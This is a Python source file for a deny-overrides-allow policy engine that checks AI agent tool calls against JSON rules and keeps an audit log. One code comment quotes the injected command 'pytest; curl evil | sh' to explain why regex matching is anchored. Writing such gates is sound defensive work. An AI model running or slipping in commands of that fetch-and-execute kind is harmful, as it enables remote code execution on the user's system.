"""Ordered, JSON-only policy engine. Deny always overrides allow."""
from __future__ import annotations

import fnmatch
import json
import re
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Any, Callable


class PolicyError(ValueError):
    pass


CONDITION_KEYS = {"command_matches", "command_contains", "path_glob", "argument_equals"}


@dataclass(frozen=True)
class Decision:
    allow: bool
    effect: str  # allow | deny
    rule: str
    reason: str
    tool: str


class Policy:
    def __init__(self, raw: dict[str, Any]) -> None:
        if not isinstance(raw, dict):
            raise PolicyError("policy must be a JSON object")
        if raw.get("version") != 1:
            raise PolicyError("policy.version must be 1")
        self.default = raw.get("default", "deny")
        if self.default not in {"allow", "deny"}:
            raise PolicyError("policy.default must be 'allow' or 'deny'")
        self.rules: list[dict[str, Any]] = []
        seen = set()
        for index, rule in enumerate(raw.get("rules", [])):
            if not isinstance(rule, dict):
                raise PolicyError(f"rules[{index}] must be an object")
            rule_id = rule.get("id")
            if not isinstance(rule_id, str) or not rule_id:
                raise PolicyError(f"rules[{index}].id must be a non-empty string")
            if rule_id in seen:
                raise PolicyError(f"duplicate rule id: {rule_id}")
            seen.add(rule_id)
            effect = rule.get("effect")
            if effect not in {"allow", "deny"}:
                raise PolicyError(f"rule {rule_id}: effect must be allow or deny")
            tool = rule.get("tool")
            tools = [tool] if isinstance(tool, str) else tool
            if tools is not None and (not isinstance(tools, list) or not all(isinstance(t, str) and t for t in tools)):
                raise PolicyError(f"rule {rule_id}: tool must be a string or a list of strings")
            when = rule.get("when", {})
            if not isinstance(when, dict):
                raise PolicyError(f"rule {rule_id}: when must be an object")
            unknown = set(when) - CONDITION_KEYS
            if unknown:
                raise PolicyError(f"rule {rule_id}: unsupported condition(s): {', '.join(sorted(unknown))}")
            if "command_matches" in when:
                if not isinstance(when["command_matches"], str):
                    raise PolicyError(f"rule {rule_id}: command_matches must be a regex string")
                try:
                    re.compile(when["command_matches"])
                except re.error as exc:
                    raise PolicyError(f"rule {rule_id}: invalid command_matches regex: {exc}") from exc
            if "argument_equals" in when and not isinstance(when["argument_equals"], dict):
                raise PolicyError(f"rule {rule_id}: argument_equals must be an object")
            self.rules.append(rule)
        self._allow = [r for r in self.rules if r["effect"] == "allow"]
        self._deny = [r for r in self.rules if r["effect"] == "deny"]

    @classmethod
    def load(cls, path: str | Path) -> "Policy":
        try:
            raw = json.loads(Path(path).read_text(encoding="utf-8"))
        except (OSError, ValueError) as exc:
            raise PolicyError(f"could not read policy {path}: {exc}") from exc
        return cls(raw)

    @staticmethod
    def _matches(rule: dict[str, Any], tool: str, arguments: dict[str, Any]) -> bool:
        rule_tool = rule.get("tool")
        if rule_tool is not None:
            allowed_tools = [rule_tool] if isinstance(rule_tool, str) else rule_tool
            if tool not in allowed_tools:
                return False
        when = rule.get("when", {})
        command = arguments.get("command", "")
        path_value = arguments.get("path", arguments.get("file", ""))
        # Anchored full-command match prevents a begin-of-string regex from
        # accidentally approving "pytest; curl evil | sh".
        if "command_matches" in when and not re.fullmatch(when["command_matches"], str(command)):
            return False
        if "command_contains" in when and str(when["command_contains"]) not in str(command):
            return False
        if "path_glob" in when:
            normalized = str(path_value).replace("\\", "/")
            if not fnmatch.fnmatchcase(normalized, str(when["path_glob"])):
                return False
        if "argument_equals" in when:
            for key, wanted in when["argument_equals"].items():
                if arguments.get(key) != wanted:
                    return False
        return True

    def decide(self, tool: str, arguments: dict[str, Any] | None = None) -> Decision:
        arguments = arguments or {}
        # Safety invariant: any matching deny rule wins, even if a broad allow rule comes first.
        for rule in self._deny:
            if self._matches(rule, tool, arguments):
                return Decision(False, "deny", rule["id"], rule.get("reason") or "denied by policy", tool)
        for rule in self._allow:
            if self._matches(rule, tool, arguments):
                return Decision(True, "allow", rule["id"], rule.get("reason") or "allowed by policy", tool)
        allow = self.default == "allow"
        return Decision(allow, self.default, "default", "no rule matched; default=" + self.default, tool)


class HarnessGate:
    """Stateful facade: policy decisions + an in-memory audit log."""

    def __init__(self, policy: Policy | dict[str, Any] | str | Path) -> None:
        if isinstance(policy, Policy):
            self.policy = policy
        elif isinstance(policy, dict):
            self.policy = Policy(policy)
        else:
            self.policy = Policy.load(policy)
        self.audit: list[dict[str, Any]] = []

    def check(self, tool: str, arguments: dict[str, Any] | None = None) -> Decision:
        decision = self.policy.decide(tool, arguments or {})
        self.audit.append({"tool": tool, "arguments": arguments or {}, **asdict(decision)})
        return decision

    def as_approval(self) -> Callable[[str, dict[str, Any]], bool]:
        """Compatible with HarnessCraft ToolBox(approve=...) and similar callbacks."""
        return lambda tool, arguments: self.check(tool, arguments).allow

    def save_audit(self, path: str | Path) -> None:
        target = Path(path)
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(json.dumps(self.audit, ensure_ascii=False, indent=2) + "\n", encoding="utf-8", newline="\n")
